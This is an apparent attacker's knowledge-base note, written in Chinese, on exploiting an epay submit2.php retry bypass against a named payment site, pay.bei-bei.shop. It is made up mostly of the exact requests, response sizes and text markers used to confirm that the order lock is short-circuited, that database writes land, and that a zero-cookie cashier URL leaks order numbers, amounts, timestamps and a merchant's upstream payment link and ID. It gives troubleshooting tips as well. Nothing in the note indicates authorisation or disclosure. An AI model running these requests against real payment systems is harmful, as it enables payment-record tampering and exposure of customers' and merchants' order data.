# epay submit2.php retry 旁路：pay.bei-bei.shop 实例的判据差异 + 顺带打通的零鉴权收银台

> 打法主体（submit2 retry 如何短路 L17 五条件锁、$typeid 用户输入直达 `Channel::submit2`）见 **kb#27883**。
> 本文只记**本实例与原始实例的三处判据差异**、以及复现时顺带打通的一个新面（差异 5）。
> 照抄 kb#27883 的判据在本实例会得出错误结论。

## 差异 1：锁语义多一维，只读判据必须用 `typeid != 已绑 type`

```
GET /submit2.php?typeid=1&trade_no=<TN>   → 200 / 1868B 「正在为您跳转到支付页面」+ JS 跳转 /pay/alipay/<TN>/
GET /submit2.php?typeid=2&trade_no=<TN>   → 200 / 3486B 「该订单已选择支付方式…」   ← 唯一有效判据
```

本实例中，`typeid` 等于订单已绑 type 且不带 `retry` ⇒ 幂等放行。而 kb#27883 的原实例里，任意 typeid 不带 retry 都返回锁提示 —— 照抄 `typeid=1` 会误判成"五字段未落地"。

## 差异 2：md5 指纹判据失效，只能 size + 中文文案 + php_tag

全站前置 Cloudflare，每个响应尾部注入 `window.__CF$cv$params={r:'<每请求唯一 ray>',t:'<ts>'}`，同一 URL 复打 md5 必变：

```
typeid=2 不带 retry 三次：b2e8cde0… / aaa3afc0… / fabb3ae7…   （size 恒 3486）
```

## 差异 3：本实例无法零鉴权自建测试单

```
GET  /user/test.php                → 404（nginx 原始 404，1662B）
POST /user/ajax.php?act=testpay    → 404
```

⇒ 只能复用既有真实单号（如商户侧 / 收银台泄露的 19 位 `trade_no`）。

## 差异 4：`/pay/pay/{trade_no}/` 源码泄露面不复现

带不带 typeid 均 `200 / 3421B`「插件方法不存在:pay」，`php_tag=0`，无 `common.php` / `PLUGIN_ROOT` / `showerror`。
⇒ 该实例 paypage 走 `Plugin::call('pay')` 且插件缺失；**kb#27582 在此不可用**。

## 差异 5（新发现面）：从 typeid=1 的跳转可直接取得零鉴权收银台

```
GET /pay/alipay/<TN>/                              → 200 / 3240B 「正在准备付款」
GET /pay/alipay/<TN>/?connect=1&network_retry=0     → 200 / 7382B 支付宝扫码页
```

第二条**零 Cookie** 即读出：

- 商户订单号 / 商品单号
- 金额 `¥171.60`
- 创建时间
- 上游汇付天下收银链接：`api.huifu.com/hostingh5?jump_id=H2026…&huifu_id=6666000208566698`

配套：

```
GET /getshop.php?type=alipay&trade_no=<TN>  → {"code":403}   （有校验，阴性对照）
```

判定要点：`?connect=1&network_retry=0` 是让收银台从"准备中"落到真实扫码页的开关；不带它只到 3240B 的中间页。

## 写库分支的落地判据（同值幂等场景）

```
typeid=<已绑type>&retry=1  → 200 / 3435B 「更新订单失败，请返回重试！」
```

含义：`UPDATE` 已执行但 `affected_rows=0`（订单本就是该 type）⇒ 证明写语句确实到达，且未造成真实字段变化。

## 完整判据矩阵（本实例）

| 请求 | 长度 | 文案 | 含义 |
|---|---|---|---|
| `typeid=2`（无 retry） | 3486B | 该订单已选择支付方式… | 锁生效（基线） |
| `typeid=2&retry=1` | 3431B | 当前支付方式无法使用 | L33 sysmsg，L17 五条件锁被短路 |
| `typeid=3&retry=1` | 3431B | 同上 | 用户输入 typeid 直达 |
| `typeid=4/5/6&retry=1` | 3423B | 支付方式(type)不存在 | 通道表校验 |
| `typeid=1&retry=1` | 3435B | 更新订单失败，请返回重试！ | UPDATE 执行、同值 0 行 |

## 失败常见原因

| 现象 | 原因 |
|---|---|
| 用 `typeid=1` 判"五字段未落地" | 本实例 typeid=已绑type 会幂等放行，判据失效（差异 1） |
| 用 md5 比对响应 | Cloudflare 注入每请求唯一 params，md5 必变（差异 2） |
| 想先自建测试单 | `/user/test.php`、`/user/ajax.php?act=testpay` 均 404（差异 3） |
| 期待 `/pay/pay/<TN>/` 出源码 | 本实例插件缺失，只回「插件方法不存在:pay」（差异 4） |
| 收银台只有 3240B「正在准备付款」 | 少了 `?connect=1&network_retry=0`（差异 5） |
| 000 / TLS EOF | 走了代理，改 `--noproxy '*'` 直连 |